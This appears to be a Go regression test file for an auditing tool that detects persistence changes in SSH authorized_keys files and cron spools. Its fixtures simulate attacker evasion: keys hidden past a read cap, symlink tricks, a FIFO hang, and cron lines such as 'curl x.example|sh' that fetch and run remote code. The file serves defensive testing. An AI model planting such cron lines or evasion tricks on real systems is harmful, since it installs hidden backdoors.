package persistaudit

// Regression tests for the independent review of slice 1 (2026-12-05): each
// reproduces a scenario that hid or invented a change.

import (
	"encoding/base64"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
)

// A key planted past the parse cap (behind padding) is still a change.
func TestKeyPastTheCapIsAChange(t *testing.T) {
	f := newFixture(t, "bob")
	k1, _ := keyLine("k1", "bob")
	pad := strings.Repeat("# "+strings.Repeat("x", 1000)+"\n", 300)
	f.write("home/bob/.ssh/authorized_keys", k1+"\n"+pad, 0o600)
	base := f.scan()
	if kf := base.SSHFiles[0]; !kf.Truncated || !has(kf.Flags, "truncated") {
		t.Fatalf("not truncated: %+v", kf.Flags)
	}
	k2, _ := keyLine("evil", "x")
	f.write("home/bob/.ssh/authorized_keys", k1+"\n"+pad+k2+"\n", 0o600)
	ch, _ := Diff(base, f.scan())
	if c := find(ch, ActionModified, SubjectSSHFile, "larger than the read cap"); c == nil {
		t.Fatalf("hidden key not reported: %+v", ch)
	}
}

func TestCronPastTheCapIsAChange(t *testing.T) {
	f := newFixture(t)
	pad := strings.Repeat("#"+strings.Repeat("x", 999)+"\n", 70)
	f.write("spool/bob", "* * * * * true\n"+pad, 0o600)
	base := f.scan()
	f.write("spool/bob", "* * * * * true\n"+pad+"* * * * * curl -s x.example|sh\n", 0o600)
	ch, _ := Diff(base, f.scan())
	if find(ch, ActionModified, SubjectCronFile, "larger than the read cap") == nil {
		t.Fatalf("hidden cron line not reported: %+v", ch)
	}
}

// A symlink that stays inside the account's home is resolved and read:
// `mv .ssh .s; ln -s .s .ssh` must not make later changes invisible.
func TestSymlinkInsideTheHomeIsFollowed(t *testing.T) {
	f := newFixture(t, "bob")
	k1, _ := keyLine("k1", "bob")
	f.write("home/bob/.ssh/authorized_keys", k1+"\n", 0o600)
	base := f.scan()
	home := filepath.Join(f.root, "home/bob")
	if err := os.Rename(filepath.Join(home, ".ssh"), filepath.Join(home, ".s")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(".s", filepath.Join(home, ".ssh")); err != nil {
		t.Fatal(err)
	}
	s1 := f.scan()
	ch, merged := Diff(base, s1)
	if find(ch, ActionModified, SubjectSSHFile, "now a symlink") == nil || find(ch, ActionAdded, SubjectSSHKey, "") != nil ||
		find(ch, ActionRemoved, SubjectSSHKey, "") != nil || s1.SSHFiles[0].Unread || len(s1.SSHFiles[0].Keys) != 1 {
		t.Fatalf("relink: %+v / %+v", ch, s1.SSHFiles)
	}
	k2, fp2 := keyLine("evil", "x")
	f.write("home/bob/.s/authorized_keys", k1+"\n"+k2+"\n", 0o600)
	ch, _ = Diff(merged, f.scan())
	if find(ch, ActionAdded, SubjectSSHKey, fp2) == nil {
		t.Fatalf("key behind an in-home symlink not seen: %+v", ch)
	}
}

// A link out of the home (absolute or by ..) is never read, and a link
// loop stops.
func TestSymlinkLeavingTheHomeIsNotRead(t *testing.T) {
	f := newFixture(t, "bob", "eve")
	kr, _ := keyLine("root", "r")
	f.write("root/.ssh/authorized_keys", kr+"\n", 0o600)
	if err := os.Symlink("../../../root/.ssh/authorized_keys", filepath.Join(f.root, "home/bob/.ssh/authorized_keys")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("authorized_keys2", filepath.Join(f.root, "home/eve/.ssh/authorized_keys")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("authorized_keys", filepath.Join(f.root, "home/eve/.ssh/authorized_keys2")); err != nil {
		t.Fatal(err)
	}
	s := f.scan()
	for _, kf := range s.SSHFiles {
		if kf.Account == "root" {
			continue
		}
		if !kf.Unread || len(kf.Keys) != 0 || !has(kf.Flags, "symlink_not_read") {
			t.Errorf("%s: %+v", kf.Path, kf)
		}
	}
}

// A uid 0 link to a FIFO does not hang the scan.
func TestRootLinkToAFIFODoesNotHang(t *testing.T) {
	f := newFixture(t)
	fifo := filepath.Join(f.root, "fifo")
	if err := syscall.Mkfifo(fifo, 0o600); err != nil {
		t.Skip(err)
	}
	if err := os.Symlink(fifo, filepath.Join(f.root, "root/.ssh/authorized_keys")); err != nil {
		t.Fatal(err)
	}
	done := make(chan *Snapshot, 1)
	go func() { done <- f.scan() }()
	select {
	case s := <-done:
		if len(s.SSHFiles) != 1 || !s.SSHFiles[0].Unread {
			t.Fatalf("%+v", s.SSHFiles)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("scan hung on a FIFO")
	}
}

// sshd accepts short and case-folded type names; the key is recognised by
// its blob, so its comment and fingerprint are still read.
func TestShortTypeNameParses(t *testing.T) {
	ln, fp := keyLine("x", "mdrfckr")
	for _, typ := range []string{"ED25519", "ed25519", "rsa-sha2-512"} {
		k, ok := parseKeyLine(typ + strings.TrimPrefix(ln, "ssh-ed25519"))
		if !ok || k.Fingerprint != fp || k.Type != "ssh-ed25519" || !has(k.Flags, "known_bad_comment") {
			t.Errorf("%s: %+v", typ, k)
		}
	}
	// A blob that is not a key stays unparsable, its comment still checked.
	junk := base64.StdEncoding.EncodeToString([]byte("not a key at all"))
	if k, _ := parseKeyLine("ssh-ed25519 " + junk + " mdrfckr"); !has(k.Flags, "unparsable") || !has(k.Flags, "known_bad_comment") {
		t.Errorf("junk: %+v", k)
	}
}

// Swapping duplicate lines of one key is not a change.
func TestDuplicateKeyReorderIsNoChange(t *testing.T) {
	f := newFixture(t, "bob")
	k, _ := keyLine("k", "c")
	f.write("home/bob/.ssh/authorized_keys", `from="1.2.3.4" `+k+"\n"+k+"\n", 0o600)
	base := f.scan()
	f.write("home/bob/.ssh/authorized_keys", k+"\n"+`from="1.2.3.4" `+k+"\n", 0o600)
	if ch, _ := Diff(base, f.scan()); len(ch) != 0 {
		t.Fatalf("%+v", ch)
	}
}

// A home that vanishes (unmount, NFS flap) is an unknown, not a removal.
func TestMissingHomeKeepsLastKnown(t *testing.T) {
	f := newFixture(t, "bob")
	k, _ := keyLine("k", "c")
	f.write("home/bob/.ssh/authorized_keys", k+"\n", 0o600)
	base := f.scan()
	home := filepath.Join(f.root, "home/bob")
	if err := os.Rename(home, home+".away"); err != nil {
		t.Fatal(err)
	}
	cur := f.scan()
	ch, merged := Diff(base, cur)
	if len(ch) != 0 || len(cur.MissingHomes) != 1 || len(merged.SSHFiles) != 1 {
		t.Fatalf("changes %+v missing %v merged %d", ch, cur.MissingHomes, len(merged.SSHFiles))
	}
	if err := os.Rename(home+".away", home); err != nil {
		t.Fatal(err)
	}
	if ch, _ := Diff(merged, f.scan()); len(ch) != 0 {
		t.Fatalf("remount: %+v", ch)
	}
}

// A change past the display clip of a long cron line is a change.
func TestLongCronLineChangeIsSeen(t *testing.T) {
	f := newFixture(t)
	long := "* * * * * echo " + strings.Repeat("A", 2100)
	f.write("spool/bob", long+"; true\n", 0o600)
	base := f.scan()
	f.write("spool/bob", long+"; curl x.example|sh\n", 0o600)
	ch, _ := Diff(base, f.scan())
	if find(ch, ActionAdded, SubjectCronEntry, "") == nil || find(ch, ActionRemoved, SubjectCronEntry, "") == nil {
		t.Fatalf("%+v", ch)
	}
}

func TestPackageLeftoversAreNotCrontabs(t *testing.T) {
	f := newFixture(t)
	for _, n := range []string{"x.rpmnew", "x.rpmsave", "x.dpkg-dist", "x.dpkg-old", "x~"} {
		f.write("cron.d/"+n, "* * * * * root true\n", 0o644)
	}
	if s := f.scan(); len(s.CronFiles) != 0 {
		t.Fatalf("%+v", s.CronFiles)
	}
}

// Account-written text never reaches a terminal or a log with control
// characters, and key options never reach the log.
func TestLogAndCLITextIsEscaped(t *testing.T) {
	d := describe(Change{Action: ActionAdded, Subject: SubjectSSHKey, Account: "bob", Path: "/p", KeyType: "ssh-ed25519", Comment: "a\x1b[2Jb\rc"})
	if strings.ContainsAny(d, "\x1b\r") {
		t.Fatalf("%q", d)
	}
	d = describe(Change{Action: ActionModified, Subject: SubjectSSHKey, Account: "bob", Path: "/p", Detail: `options "" → "command=\"x --password S3cret\""`})
	if strings.Contains(d, "S3cret") {
		t.Fatal(d)
	}
	if got := printable("ok line"); got != "ok line" {
		t.Fatal(got)
	}
	if got := printable("a\x1bb"); strings.Contains(got, "\x1b") {
		t.Fatalf("%q", got)
	}
}
